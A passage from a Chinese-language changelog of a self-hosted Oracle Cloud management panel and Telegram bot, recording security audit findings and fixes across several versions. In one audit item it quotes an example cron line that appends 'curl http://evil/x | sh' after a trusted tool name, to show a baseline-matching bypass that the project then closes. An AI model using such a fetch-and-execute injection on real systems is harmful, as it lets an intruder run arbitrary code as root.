- **Bot L4（低）**：Bot 完全无视 `DEMO_MODE`，演示隔离只在 Web 侧。修法：Bot 加 `MBOT_DEMO_MODE` 检查，演示模式下危险写操作直接拒绝；文档写明 `/command` 本质上等同目标主机 root shell，不在演示隔离范围内。
- **供应链 L1（低）**：install.sh 拉 nginx 签名密钥的 curl 缺 `--proto`/`--tlsv1.2`。修法：补上，与另三处一致。
- **供应链 L2（低）**：`dd_security.sh` 自身无发行版门禁（门禁只在调用链上游）。修法：脚本顶部加 os-release `ID=debian|ubuntu` 检查，非 apt 系明确报错退出。
- **供应链 L3（低）**：DD 的 Debian 13 判断不一致（`_is_debian13` 去引号解析，`verify` 用子串要求带引号）。修法：verify 复用 `_is_debian13` 的解析逻辑。
- **供应链 L4（低）**：`check_desensitize.sh` 有三处检测盲区（无 Telegram Token、Cloudflare Global Key、Bark Key 规则；`screenshots` 整目录跳过；只扫工作树不扫 git 历史）。修法：补三类凭据模式；`screenshots` 只跳图片扩展名；新增可选 `--git-history` 模式。
- **供应链 L5（低）**：流量看门狗仍只有 iptables 后端（已记录的残留缺口）。本轮未做 nft 后端（工作量大）；改为看门狗启动与自检时缺 iptables 明确告警并记日志。
- **供应链 L6（低）**：`client_ops.py` 的 GPG 校验在超时/执行失败时静默跳过。修法：`tag_verify=None` 时也记一条 warning。

### H-01：钉死 tag/commit 锚点（第 6 轮外部审计，parent 核对属实）
- `MBOT_PINNED_COMMIT` 三处同步填为 v2.29.0 的真实 head `138aac6ed13d12317642f0ddd2470b83dd4a2a6b`（install.sh、scripts/deploy.sh、tgbot/client_ops.py）；校验逻辑一字未动（未改弱）。
- **GitHub 仓库上没有任何 tag**（`git ls-remote --tags` 返回空，main=138aac6e）：install.sh 新装 `git clone --branch v2.29.0` 与升级的 tag 校验目前都会直接失败中止，钉死安装路径根本跑不通（不是能被绕过，是跑不通）。**填了 commit 但 tag 不存在时全部 fail-closed、无兜底、无回落**：新装 clone 直接失败 die 中止；升级 `git rev-parse refs/tags/v2.29.0^{commit}` 找不到 die 中止；deploy.sh clone 失败即退出、线上版本未动；client_ops 抛“升级拒绝”且 checkout/pip/重启均未执行；tag 建好且指向 138aac6e 后三路全部通过；tag 被移动到别的 commit 后三路均拒绝（以前 COMMIT 为空时这一步不执行、会放行）。
- **TAG 保持 v2.29.0 不动**：TAG 与 COMMIT 必须配对。TAG 若升到 v2.29.1 而 COMMIT 仍是 v2.29.0 的 head，校验必然失败——现在根本没有 v2.29.1 tag，打好后它指向的也是新 commit。所以本轮只填 COMMIT；等 v2.29.1 的 tag 打好后，TAG 与 COMMIT 再一起动。
- **打 tag 的路（只调查，未执行）**：经 Muse 的 GitHub 连接器查过，46 个工具里没有 `create_tag` / `create_ref` / `create_release`，tag 相关只有读工具，`push_files` 快照推送明文排除 tags——**这轮打不了 tag**。能打的路（需另外授权/操作，均未执行）：有写权限的机器上 `git tag v2.29.0 138aac6e && git push origin v2.29.0`、GitHub 网页 Releases → Draft a new release、或 GitHub API create-ref + PAT。本地树也不是 git 仓库。
- **GPG 保持 warn-only**：仓库没有签名 tag、没有密钥基础设施，现在改成失败会让所有安装/升级都失败。密钥由谁持有、公钥如何分发到安装目标，等用户定，之后才能把校验收紧为失败。
- **需要用户做的决定**：(1) 谁、以哪种方式创建 v2.29.0 tag 并指向 138aac6e（建好后须再核对一次指向）；(2) GPG 签名密钥由谁持有、公钥如何分发；(3) v2.29.1 发版时 TAG 与 COMMIT 一起动（TAG=v2.29.1，COMMIT=新 head）。

### Gemini 外部审计第 5 批（低危 2 项，parent 已逐项核对代码）
- **nginx-auto-update.sh Coraza 降级（低）**：Gemini 称 Coraza 无候选包时降级只升 nginx + WARNING。核实：apt-get 失败并非静默——`if ! apt-get install ...; then rollback_nginx ...; echo ERROR; exit 1`，失败会回滚并记 ERROR；无 Coraza 包时只升 nginx 是 v2.28.0 已记录的有意行为（Ubuntu 无 Coraza 包）。不算新漏洞。只做文档/日志层小改进：成功行里明确写清 Coraza 状态（`upgraded to X (Coraza: 已同步升级/未升级（本发行版无 Coraza 包）)`），不再只靠中途一条 WARNING；升级逻辑本身一字未动。
- **vps_security_guard.sh 基线自动采纳（低）**：`is_known_good_line` 全行锚定模板匹配后自动采纳进基线并 Bark 通知。核实机制确实存在（`:193 baseline_check`、`:233 is_known_good_line`、`:357-398 自动采纳`），但 Gemini 的绕过场景（已能写 /usr/local/bin 并改 crontab）等于已拿到 root，到那一步攻击者直接改守护脚本本身就行，采纳检查挡不住。**真正可利用的窄口子是另一处**：模板尾部 `([[:space:]].*)?` 会放过已知工具名后追加的注入——`*/10 * * * * root /usr/local/bin/vnstat --x; curl http://evil/x | sh` 整行仍匹配模板（`;` 后内容被 `.*` 吃掉），且 `is_known_good_text` 子串匹配会让可疑检查跳过该行。修法：模板匹配后加尾部元字符检查，先去掉我方合法的 `>>` 与 `2>&1`（自家 cron 行确实用它们重定向日志），再拒 `; & | 反引号 $( < >` 任一残留，单 `>` 覆盖重定向也不认；自家 4 类 cron 行（含 `>> /var/log/... 2>&1`）回归测试全部放行。**sha256 白名单评估结论：不做**——(1) 我方工具随 M_Bot/DD 升级会合法变哈希，白名单须由同一条升级链更新，而有写权限的攻击者同样能改白名单；(2) 守护脚本查的是持久化“行”而非二进制，注入点在行尾参数，验二进制哈希堵不住行尾；(3) root 攻击者可直接改白名单与守护脚本本身。残留：可疑标记仍以前置 `is_known_good_text` 子串匹配为门（提及我方工具名的行跳过可疑检查），被尾部检查拦下的注入行只会走“待确认”通知（minuet 级）而非“可疑”报警——内容仍会随通知发给用户，不算静默，但分级偏低；改动门禁语义有误报自家行的风险，本轮不改，记为已知残留。

### 未改 / 接受现状
- L7（CSRF/WS 无 Origin 默认放行）：复核结论成立，维持现状（SameSite=lax 兜底，严格模式开关保留）。
- M12：lego 锚点仍是安装时自记的哈希（上游只公布 tarball 哈希，未单独公布二进制哈希）；续期脚本现重验记录哈希，防非 root 篡改/误操作，防不了已获 root 改写记录文件的攻击者。
- M13：SSRF 校验与连接间的 DNS 重绑定 TOCTOU 仍无 IP pinning、无法彻底消除（上轮已接受，本次确认无恶化）。
- 审计员称 2 项失败的测试（`test_iam_reset_button_is_not_filtered_by_current_user_or_capability`、`test_iam_reset_route_delegates_permission_to_oci`）：本地与 .160 全量均通过，系对方环境问题（缺 paramiko/跑法不同），非代码问题，未改测试。
- M1 确认 nonce 未迁移的确认点（实例启停/终止、换 IP、改规格、删启动盘/备份/保留 IP/IPv6/Bucket/对象、批量操作、删 MFA、建用户/密钥等）仍只带 idx，执行分支仍有 idx 重查与授权检查，但无 nonce 绑定/TTL，见 `tgbot/confirm.py` 的 `UNMIGRATED_CONFIRM_ACTIONS`。
- 外部审计任务 5 要求的“新版本 ZIP”不做：发布物是 GitHub 推送 + .160 部署，按既有流程走。

## [2.29.0] - 2026-11-30

本版含两部分：第六份审计（基于 GitHub v2.28.0）的发现修补，以及上一轮遗留的 L15（移出组 / 删 Policy / 删组）新功能。另含一项此前未推送的本地修补：机器人端死 DEFAULT 占位（见下）。

### 第六份审计发现与修补（基于 GitHub v2.28.0，head cfdde2b）
审计分三组进行（Web 面板 IAM/RBAC、Telegram 机器人 + 配置/密钥存储、仓库泄露 + 安装/脚本/OCI 供应链），另复核上一轮残留 L7/M12/M13 与 v2.28.0 各修补的回归。核实通过、无需改动的有：H1 名单 fail-closed + bootstrap、H2 profile 白名单绑定、H3 用户列表过滤 + 邮箱页同类泄露、H4 demo 中间件 + bind-domain、H5 机器人/面板 host-key 确认流程（含 fail-closed 兜底策略）、H6 lockfile + 钉死 tag、M1 最后管理员检查、M2 list_api_keys、M3 低权 Policy 合并禁令、M5/M6 角色管理接口、M9 HMAC 计划信封 + 触发时重校验、M10 reauth 限流、M11 fcntl 凭据锁、M14 登录码烧码 + 发码频控、M15/M16、IPv6 开关接口与机器人回调、demo 中间件对 /api/iam 的全覆盖；脱敏扫描通过，仓库无真实 OCID/密钥泄露。
- **A2（中）**：`git tag -v` 尽力校验此前只在 install.sh 有，`tgbot/client_ops.py::verify_pinned_head` 与 `scripts/deploy.sh::verify_pinned_head` 只做 commit 相等校验、不尝试签名校验。修法：两处都补上 warn-only 的 `git tag -v`（未签名/本地无公钥时只告警、不阻止升级，与 install.sh 同款）；`MBOT_PINNED_COMMIT` 仍留空（GitHub 上还没有 v2.29.0 的 tag，等推送打 tag 后再填真实 commit），GPG tag 签名基础设施只做代码侧准备、不自行生成签名密钥（等用户定）。
- **A3（低）**：OCI 代理保存时 DNS 解析失败默认放行（`web/routes/settings.py::set_proxy` 没传 `fail_closed=True`，与 Bark 配置保存的 fail-closed 不一致）。修法：补 `fail_closed=True`，解析失败的代理域名直接拒绝保存。
- **A4（低）**：抢机计划文件损坏（corrupt）时触发静默跳过，只有验签失败（tampered）才记一条 failed 任务，面板上看不到“计划被拦住了”。修法：`_run_plan_job` 对 corrupt 同样记一条 failed 任务。
- **L7（接受现状，不改）**：CSRF/WS 无 Origin 默认记告警仍放行。复核结论：会话 Cookie 是 `SameSite=lax`（`web/routes/auth.py`、`web/app.py`），跨站 POST 本来就带不上 Cookie，中间件只是纵深防御；直接拦截会误伤 curl/API 客户端与 Bot 回调。`MBOT_CSRF_REQUIRE_ORIGIN=1` 严格模式开关保留（默认关）。
- **M12/M13 残留（接受现状，写明局限）**：lego 二进制哈希锚点仍是安装时自记的哈希（上游只公布 tarball 哈希，未单独公布二进制哈希，防不了已获 root 改写记录文件的攻击者）；SSRF 校验与连接之间的真 TOCTOU 仍无 IP pinning、无法彻底消除（Bark 保存 fail-closed + 发送前复核 + 禁重定向已在）。
- **机器人端死 DEFAULT 占位（此前未推送，随本版发出）**：GitHub v2.28.0 的 `tgbot/config.py` 仍写死“DEFAULT 一定在”（只修了 `web/config.py`），机器人账号列表在删管理员账号后仍会挂一个无凭据的死 DEFAULT。本地树此前已修（`_build_profiles()` 只在 DEFAULT 有真实凭据时收录 + `effective_default_profile()` 回落规则 + 回归测试），本版随 2.29.0 一起发出；`effective_default_profile` 回退逻辑与零账号保留占位符的例外均未动。

### L15：移出组 / 删 Policy / 删组（新功能）
- OCI 层（`oci/iam.py`）新增封装：`remove_user_from_group()`、`delete_policy()`、`delete_group()`，以及选目标用的 `list_groups()`、`list_policies()`、`list_user_groups()`；授权动作新增 `remove_from_group` / `delete_policy` / `delete_group`（`oci/iam_authz.py`，删 Policy/删组只在 super_admin 允许集里，移出组对 IAM 低权管理员开放普通组，Administrators 组只允许 super_admin 动）。
- 移出组保护（与加组对称）：受保护目标拒绝；目标组是 Administrators 时做最后管理员检查（查不到拒绝，不按“不是最后管理员”放行）与“不能移出自己”检查；组名先解析再授权（只传 group_id 也绕不过管理员组限制）；tenancy 解析不到时拒绝。
- 删组保护：Administrators 组永远不许在 M_Bot 里删；非空组拒绝（须先逐个移出成员）；成员查不到时拒绝；组不存在拒绝。删 Policy：删前先查租户下确有该 Policy，super_admin 专用。
- Web 路由（`web/routes/iam.py`，super_admin 专用入口均需 reauth + 记审计日志，demo 模式下 /api/iam 整段前缀已被中间件拦截）：`GET /api/iam/groups`、`GET /api/iam/policies`、`GET /api/iam/users/{user_id}/groups`、`DELETE /api/iam/users/{user_id}/groups/{group_id}`（锁内最后一次重查受保护状态，禁移当前 API 用户出 Administrators 组）、`DELETE /api/iam/policies/{policy_id}`、`DELETE /api/iam/groups/{group_id}`。
- 机器人端：用户详情页加“👥 移出组”（列出所在组 → 选组 → 二次确认执行，确认前重查最后管理员）；云账户列表加“👥 组管理（删组）”与“📜 策略管理（删 Policy）”（仅 super_admin 渲染，点某项 → 二次确认执行）。确认执行层全部重新鉴权 + 重查，核心函数内部还有最后一道检查。
- 钉死版本升到 v2.29.0（install.sh / deploy.sh / client_ops.py 的 `MBOT_PINNED_TAG` 默认值与 VERSION、README 顶部同步改；`MBOT_PINNED_COMMIT` 仍留空，待推送打 tag 后填）。

## [2.28.0] - 2026-11-30

本版含三部分：死 DEFAULT 占位修补（原 2.27.1，未单独推）、第五份独立安全审计全修（6 高危 + 16 中危 + 15 低危）、IP 管理 IPv6 开关新功能 + 实例侧脚本跨发行版。

### 死 DEFAULT 占位修掉（原 2.27.1）
- 删掉管理员账号后，面板与机器人账号列表仍显示一个无凭据的 `DEFAULT`（代码写死“DEFAULT 一定在”，compartment 是占位符），浏览器默认账号也还是它，实例/硬盘/云报告接口全报 500、页面刷新转半天。修法：`_build_profiles()` 只在 `DEFAULT` 有真实凭据时才收录（配置文件里有 `[DEFAULT]` 段，或 env 里有真实的 `MBOT_COMPARTMENT_DEFAULT`）；新增 `effective_default_profile()`（`DEFAULT` 在就用它，否则主区新加坡优先、再按名字排序）；`DELETE /api/profiles/{profile}` 去掉 `DEFAULT` 禁删守卫（只留“至少保留一个账号”）；列表接口的 `default` 字段随之回落到现存账号。例外：一个账号都没有时（全新安装未配账号）仍保留占位 `DEFAULT`，否则大量默认走 `DEFAULT` 的代码会直接抛错而不是报配置错误。新增回归测试（无凭据时 `DEFAULT` 不进列表、空账号时保留占位、默认账号回落规则、删 `DEFAULT` 放行且默认账号切换）。

### 第五份独立安全审计全修（基于 GitHub v2.27.0）
- **高危 H1**：受保护名单为空不再 fail-open。名单文件缺失/损坏/不可读时 fail-closed（拒绝全部管理员操作并记告警日志）；bootstrap 只允许显式一次性开关 `MBOT_PROTECTED_ADMINS_BOOTSTRAP=1`（+ 审计日志），名单一旦非空自动关闭，损坏永不 bootstrap；`resolve_actor_role` / `caller_may_manage_admins` / `detect_profile_capability` 均走状态感知路径；“删服务端名单文件停用保护”的文案已改掉。名单文件格式未动（0600 原子写）。
- **高危 H2**：调用方身份不再由客户端自选 profile 决定。新增 `oci/iam_profile_binding.py`（`MBOT_IAM_PROFILE_ALLOWLIST` 白名单、`server_bound_profile()`、`resolve_data_profile()`）；Web `_caller_ocid` 恒用服务端绑定 profile，请求 profile 只作数据选择、不在白名单 → 403；Bot 切换 profile 拒白名单外；MCP 6 个工具 profile 由服务端固定。
- **高危 H3**：`GET /api/iam/users`、`GET /api/iam/protected-admins`、`GET /api/iam/capability` 加角色校验；`current_api_user_id` 只返回末 4 位；非 super_admin 的 `hidden_protected_count` 一律 0；受保护名单查询仅 super_admin 可见；capability 对非 super_admin 剥离 groups。顺带修了 `web/routes/email.py::list_all_users` 的同类泄露。
- **高危 H4**：demo 访客写真实 CF DNS 已堵。`bind-domain` 路由内 `is_demo()` 直接 403 + 中间件第二道拦截；409 分支不对 demo 用户回显已有记录内容。
- **高危 H5**：机器人端 SSH 去掉 AutoAddPolicy，改用 `web/ssh.py` 的 `ConfirmingHostKeyPolicy` + 待确认流程；删除静默 `save_host_keys`；未知/变更密钥报错并指引去面板 Web SSH 确认指纹。
- **高危 H6**：两条升级路径钉死。Telegram 一键升级与 `scripts/deploy.sh` 统一走 `MBOT_PINNED_TAG` + `verify_pinned_head`（tag/commit 校验不过即停，不动线上版本）；pip 全改 `pip install --require-hashes -r requirements.lock`。
- **中危**：M1 `delete_user()` 核心函数内移入 `is_last_admin` + 删前核实（`tenancy_id` 可选参数，推导不到直接拒绝）；M2 `list_api_keys(caller_ocid=None)` 直接拒绝；M3 已存在 Policy 的旧语句合并前同样校验禁令（命中拒绝并告警，无害旧语句保留）；M4 MCP 全部 6 个工具统一走角色校验且 profile 由服务端固定（文档标明仅限可信本地使用）；M5 新增 super_admin 专用的角色管理 API（`GET /api/iam/roles`、`POST /api/iam/roles/set`，需 reauth + 审计日志）；M6 `set_role` 登记失败重试 1 次，仍失败返回警告（`role_warning`）并记审计日志；M7 install.sh 默认钉死 tag 改为 v2.28.0，`verify_pinned_head` 增加 commit 一致性校验与 `git tag -v` 尽力校验（**待推送后补 `MBOT_PINNED_COMMIT` 真实锚点；GPG tag 签名基础设施待后续**）；M8 全部安装路径改 `pip install --require-hashes -r requirements.lock`，pip 自身钉死 `pip==26.3`；M9 `grabber_plans.json` 加 HMAC 签名（与 tasks.json 同款信封，复用同一密钥），触发时对 shape/ocpus/memory_gb 与 ssh_keys_file 做与 `add()` 相同的范围校验，旧无签名文件告警一次并自动重签；M10 `POST /api/auth/reauth` 与改密码旧密码校验失败计入限流（5 次锁定，1 分钟起、翻倍、30 分钟封顶，reauth 与登录计数分开）；M11 `instance_credentials.json` 跨进程写竞争改 `fcntl.flock`；M12 lego 已装二进制每次重验文件哈希（记入 `.lego.sha256`），下载 curl 加 `--proto '=https' --tlsv1.2 -f`；M13 SSRF：黑名单补 `fc00::/7`、`0.0.0.0/8`、`100.64.0.0/10`，Bark 配置保存时 DNS 失败直接拒绝，Bark 发送前复核目标地址并禁跟随重定向；M14 Telegram 登录码错 4 次仍可用、第 5 次才作废，send-code 加每小时 10 次 / 每天 30 次上限；M15 DD 主机密钥不再 TOFU：`MBOT_INSTALLNET_SHA256` 环境变量覆盖已删除（只认常量），`expected_fingerprint` 已贯通到底层（**调用方暂传 None：OCI 没有可信的新系统指纹来源，DD 重装后旧指纹作废，不传时记告警并进任务日志**）；M16 `--no-check-certificate` 已从 `oci/client.py` 的 CLI 白名单删除（显式开关 `MBOT_ALLOW_INSECURE_OCI_TLS=1` 才放行并告警）。
- **低危**：L1 known_hosts 写盘改 `mkstemp` + 先 chmod 再 replace；L2 签名密钥文件既存收紧 0600、再生无 0644 窗口；L3 cpu-models 加 demo 分支；L4 WebSocket 票据改走 `Sec-WebSocket-Protocol` 子协议，`?ticket=` 已删；L5 登录成功时旧 100k 哈希自动升级到 600k；L6 Bot 开机密码文案加“记下后请立即删除本条消息”（展示行为未变）；L7 CSRF/WS 无 Origin 默认记告警仍放行（直接拦截会误伤 curl/API 客户端与 Bot 回调），另加 `MBOT_CSRF_REQUIRE_ORIGIN=1` 严格模式开关；L8 SFTP 8 个操作点在真正操作前再复核一次真实路径；L9 证书页域名先校验再拼路径、拼完再验仍在证书目录内；L10 nginx 源改 https；L11 创建 Bot API 用户按钮只对有权限的角色渲染；L12 非管理员看不到隐藏账号的数量；L13 删除前最后一次原子重查（Web 进程内锁 + Bot 确认前重查）；L14 `can_manage_users` 不再由 list 成功推断。**L15 未做**：OCI 层没有删组/删 Policy/移出组等封装，需另立任务。
- **注意**：H1 fail-closed 让 `require_privileged_profile` 第一次真正生效——部署后 `API_USER_*` 账号如未在角色表登记，面板创建实例等计算写接口会 403（它们是控制台手动建的，未走面板“建 Bot 用户”流程登记角色）。解法二选一：把 `API_USER_*` 的 OCID 在角色表里登记为 `iam_admin`，或放行 `bot_api` 过该守卫——部署时由管理员定夺，本版未改这处语义。

### IP 管理 IPv6 开关（新功能）
- 弹窗在换 IP / 附加 IPv6 / 删除 IPv6 旁新增“暂时关闭 IPv6”与“开启 IPv6”。语义是系统内开关、不动云上分配：暂时关闭 = SSH 进实例跑运行时 sysctl（all+default `disable_ipv6=1`，不写 `/etc/sysctl.conf`，重启恢复）；开启 = 无地址先走现有附加流程、再 sysctl 启用并校验 global 地址出现。新增 `POST /api/instances/{id}/ipv6/disable` 与 `/ipv6/enable`（含 demo 模式假成功；无 root 密码报 400 并明说需先保存密码；SSH 失败只返原因不透堆栈）。弹窗 IPv6 一行能显示“已关闭（系统内禁用）”状态（详情 extras 加 `ipv6_disabled`）。Bot 端同步加两个回调。i18n 中英双语。390px 实测渲染无溢出。

### 实例侧脚本跨发行版（Debian/Ubuntu）
- 实例上执行的命令与脚本不再只按 Debian 写：IPv6 开关命令只用内核接口（sysctl / /proc）与通用工具（ip），sysctl 缺失回退写 `/proc`，禁用 `systemctl restart networking` / `ifup` / `netplan` / NetworkManager 等发行版专属操作，开启后地址没回来只轮询等待、超时如实返回。
- `scripts/dd_security.sh`：`grep -oP` 改 awk、SSH 端口补 drop-in 与 `sshd -T`、fuser 缺失改看锁文件、装包清单补 cron/iptables/iproute2、BBR 另写 modules-load.d、服务重启失败不再 abort 全脚本。
- `scripts/nginx-auto-update.sh`：仓库 URL 按 os-release ID 分支（debian/ubuntu 分开）；Coraza 包无候选版本时只升 nginx 并记 WARNING；gpg 缺失明确报错。
- 流量看门狗（`oracle_traffic_guard.py` 与 `oracle_traffic_ultimate.py`）：SSH 端口补 `sshd -T` 与 drop-in、纯 IPv6 主机 curl 不再只用 `-4`、无 iptables 时熔断 fail-closed（不发 Bark、不写状态）、网卡识别改默认路由优先。
- `tgbot/monitoring.py`：包管理器按 ID/ID_LIKE 四分支（apt/dnf/pacman/zypper）、熔断命令无 iptables 时明确报错、端口探测补 `sshd -T`。
- **做不到的缺口（等用户定夺）**：无 iptables 的机器没有 nft 原生熔断后端（现为 fail-closed）；`dd_security.sh` 整体仍是 apt 系（DD 目标就是 Debian 13）；Oracle Linux 上 vnstat 在 EPEL 里（自动配 EPEL 需另定）；Ubuntu 上 Coraza 仍无包（只能只升 nginx 并告警）。

## [2.27.1] - 2026-11-30

未单独发布，内容并入 2.28.0（见上）。

## [2.27.0] - 2026-11-29

安全审计修复专版（四份审计报告合并，30 项）。本次不新增业务功能，只修安全问题与权限模型。

- **IAM 权限模型重做（P0）**：普通用户与高级管理员创建拆成两个入口（普通用户只调 `create_user()` 不加组；建高级管理员走独立接口，仅超级管理员可调、需额外确认）；高级管理员 OCID 受保护名单（服务端统一校验、不看用户名，落盘 0600，列表对非管理员隐藏）；RBAC 四角色（超级管理员 / IAM 低权管理员 / 只读用户 / Bot API 用户）后端强制执行，MCP 同样检查；统一 `authorize_iam_action` 覆盖删/改用户、改邮箱/描述、重置密码、增删 API Key、改组、改 Policy、MFA；删除检查改 fail-closed（`is_last_admin` 查询失败/超时/组信息不全一律拒绝，删前重查目标用户与组成员）；防自我提权（低权用户不能靠建用户、改 Group/Policy、进管理员组间接提权）；账单读权限与 IAM 管权限分开授权。
- **低权 web 账号支持**：`detect_profile_capability()` 按 OCI 返回的权限/组成员判断当前 profile 是低权还是管理员，失败时按低权处理（fail-closed）；权限不足时返回明确中文错误（说明需要管理员 profile），不把 OCI 原始错误透给前端；低权时前端隐藏/禁用管理员入口，后端同样拒绝；新增 `GET /api/iam/capability` 与 `GET /api/profiles/{profile}/role`；低权组最小权限 Policy 模板见 `docs/low-priv-policy.md`。**注意：OCI Policy 本身无法按目标 OCID 限制 `manage users in tenancy`，高级管理员保护只能靠 M_Bot 后端执行；受保护名单必须在换低权账号前先登记好，空名单是 bootstrap 期、调用方暂按管理员处理。**
- **严重项**：演示模式隔离补全（未登录访客只能看模拟数据，hosts/bark/dns/gfw/settings/iam/batch/rescue/ssh/sftp 等写接口一律 403）；root 密码不再进 TG/Bark 通知与 Web 返回（`GET /password` 只返 `has_root_password`，创建当次一次性显示除外；串行控制台自动登录随之停用，密码不再发给浏览器）；`tasks.json` / `grabber_plans.json` 加 HMAC 签名 + 字段白名单，抢机计划最小间隔 5 分钟、触发重校验归属；凭据库与全部 JSON 写盘改为原子写 0600，chmod 失败报错不吞；本地 docs 按公开版脱敏改写，根目录补 `.gitignore`，新增推送前脱敏扫描脚本 `scripts/check_desensitize.sh`；供应链：xray 去 curl|bash 改固定版本 + SHA256，install.sh 固定 Tag/Commit + 升级前备份并验证差异、去掉 `git reset --hard origin/main`，lego v5.7.0 验官方 SHA256。
- **高项**：DD 去掉 `wget --no-check-certificate`、加 SHA256，DD SSH host key 指纹钉住，DD 密码防注入；通知 chat_id 统一校验白名单；`/command` 黑名单改为“等同 root shell”+ 审计日志；OCI 配置值含换行直接拒绝 + 字段白名单；熔断补 ip6tables、先发 Bark 再 DROP；依赖精确 pin + `requirements.lock`（61 个包，全部带 hash）；WebSSH：AutoAddPolicy 改可信指纹、Token 不走 URL、WebSocket 加 Origin 校验、会话绑定创建者、手动主机/端口限内网；登录：PBKDF2-SHA256 提高到 600,000 次（评估后决定不迁 Argon2id，见 `web/auth.py` 注释）、用户名 + IP 双维限速、敏感 IAM 操作需重新认证（10 分钟有效）。
- **中/低项**：会话 token 只认 HttpOnly Cookie，改密吊销全部旧会话；CSRF + 安全头；验证码进 SQLite + GET 限流；XFF 只信可信反代；hosts 等 JSON 0600；对象存储上传限 100MB 流式；错误对外脱敏；SFTP Content-Disposition RFC5987；Bark Key 只显示一次；代理/Bark URL 禁内网段；MCP 标注仅本地 stdio、字段白名单；脚本小项（nginx 密钥指纹、续期参数引用、域名/IP 校验、fail2ban、地理接口 HTTPS、去 shell=True、mktemp、端口范围、卸载列残留）；补 `SECURITY.md` 与 Dependabot/pip-audit 计划。

## [2.26.3] - 2026-11-29
- 串行控制台自动登录成功后自动回车一下：登录成功（2.5 秒无失败信号）时除了打印“已用保存的开机密码自动登录”，再向控制台发一个 `\r`，让 shell 刷出新提示符；登录过程中已打好的命令也会随之执行，不用再手动按回车。

## [2.26.2] - 2026-11-29
- 串行控制台密钥默认值统一：`oci/instance.py` 的 `get_serial_console` 与 `web/ssh.py` 的 `_console_private_key_path` 默认都改走 `~/.ssh/id_rsa.pub`（RSA），与 `oci/console.py` 一致。以前这两处默认走 `id_ed25519.pub`，与 console.py 要求 RSA 不一致：连接用 RSA 注册、连接时却拿 Ed25519 私钥，报 401 认证失败（.160 上已用 `MBOT_CONSOLE_SSH_KEY_FILE` 指向 console_rsa 临时修好）。新增 `TestConsoleKeyDefault` 回归测试（三处默认值必须都是 id_rsa.pub）。

## [2.26.1] - 2026-11-29
- 密码格直接带输入框：没存密码的实例，卡片与详情弹窗不再只显示“填写密码可以直连 SSH”文字，格子里直接就是输入框 + 保存按钮（占位“输入初始开机密码”），不用先点 ✎。填了密码才能直连 SSH 和救机。已存密码的卡片仍显示 •••••••• + 复制/✎，点 ✎ 才进编辑态；空密码前端拦截、不发请求。保存走同一个 `POST /api/instances/{id}/password` 接口，存好后卡片与详情都变掩码显示；真密码永不进 DOM。

## [2.26.0] - 2026-11-29
- IPv6 自动开启：创建表单的 IPv6 开关不再是摆设。开 IPv6 时抢机前自动检测并补齐缺失的层：VCN 没有 IPv6 前缀就加一个 Oracle GUA /56，子网没有 /64 就从 VCN 的 /56 里分一个未占用的，路由表没有 `::/0` 就补一条走 Internet Gateway（没有就新建一个），抢到实例后主 VNIC 还没 IPv6 就再分一个。已配好的层自动跳过，补不齐只记事件、不停抢机（实例照常建，只是可能没 IPv6）。新增 `oci/network.py` 的 `ensure_ipv6_for_subnet` / `ensure_ipv6_for_instance` 与 `oci/client.py` 的 9 个 SDK 读写方法（VCN/子网/路由表/IGW，方法名与签名对照 OCI SDK 2.193.0 核实）。网页版 IPv6 默认改成开，与机器人一键开机对齐。
- SSH 公钥上传按钮：创建表单的 SSH 公钥路径框旁加“上传 .pub”按钮，选文件后直接上传到面板服务器（新增 `POST /api/ssh-keys/upload`，multipart，需登录，演示模式拒绝），校验每行是合法公钥、拒绝私钥内容、上限 16KB，追加去重写进公钥文件（0600），成功后自动把路径填进输入框。DD 后补公钥走同一条链路。
- DD 后补公钥 BUG 修复：`oci/dd_init.py` 的 `add_ssh_keys` 函数定义行丢失，实现体掉进 `upload_files` 的 finally 之后成了不可达死代码，DD 后补公钥调它会 NameError、后台线程静默死亡，dd_done/init_done 永不触发。已把定义行补回，DD 完成后面板用 root 密码 SSH 进去追加公钥恢复正常。
- 一键开启防火墙修复：机器人“开放云面板端口”一直报“未配置面板安全组”，因 `MBOT_PANEL_SECURITY_LIST_ID` 从未填过。现从面板服务器所在子网查到真实安全组 OCID 并写进部署配置；另修了一个隐藏问题：机器人原来拿当前工作区的账号去改安全组，当前是新加坡账号、面板在圣何塞，OCI 会拒掉，现按安全组 OCID 的区域自动找对应的账号（圣何塞 ACCOUNT2），找不到才回退到当前账号。
- 实例卡片文案：“未保存”改成“填写密码可以直连 SSH”，一眼能看出点它干什么。
- 安全脚本去写死密钥：`scripts/vps_security_guard.sh` 里写死的 Bark 设备 Key 后备值已去掉（该值曾出现在公开仓库与聊天记录，视为已泄露须轮换），找不到 Key 时留空、不推送。

## [2.25.6] - 2026-11-28
- 抢机 LimitExceeded 先核实再停抢：OCI 配额计数偶有同步延迟，一次误报不应停掉整轮抢机（2026-11-28 新加坡 E2 实测：launch 报 standard-e2-micro-core-count 超限，但 Limits API 当时显示可用 2、已用 0）。现在遇到 LimitExceeded 时按形状分三项核实再决定：E2.1.Micro（AMD）核实 standard-e2-micro-core-count，A1.Flex（ARM）核实 standard-a1-core-count 与 standard-a1-memory-count（都走 Limits API，新增 `OCIClient.sdk_get_resource_availability`；实测 a1-core-count 可用 247、a1-memory-count 可用 1653），硬盘不走 Limits API——实测 total-storage-gb 的服务上限是 61TB、不是免费额度，硬盘按额度页算法现算未删启动盘总量对照 200GB 免费上限；三项都有余量就继续抢，连续误报 3 次、任一项真用完或核实失败时才停下并通知（通知里写明哪项真用完了）。未列出的形状无法核实，保持立即停抢。
- 免费额度页实例名不再显示 `[object Object]`：后端返回的是对象（`{id, display_name, ...}`），`quota.js` 直接 join 打出了 `[object Object]`，现先取 `display_name` 再拼。
- 设置齿轮下拉菜单：顶栏齿轮点开可改面板密码、重启面板。改密码走 `POST /api/auth/change-password`（须重启生效）；重启走新增 `POST /api/system/restart`（登录后可用，演示模式拒绝；先回响应再重启 web，bot 与 web 同前缀时一起重启）。菜单带开关与外点关闭，重启后 4 秒自动刷新页面。
- 实例卡片“初始开机密码”可填写/可改：没存密码的老机器点 ✎ 补填，已存的点 ✎ 输新密码修改，复制按钮照常。新增 `POST /api/instances/{id}/password` 写进服务端凭据库（0600），一键 SSH 与 DD 步骤可直接用。输入框永不预填已存密码，真密码绝不进 DOM。
- 全站英文翻译：英文模式真正全是英文。18 个模板 + 17 个 JS 文件补齐翻译，字典从 164 条扩到 1280 条；另补了 app.js 的复制提示、确认框按钮、相对时间、日期本地化、区域“主区”、备份提示与主题提示。仍有少量后端返回的中文（如抢机/救机详情里的后端文案）前端字典翻不了，留待后续。

## [2.25.5] - 2026-11-28
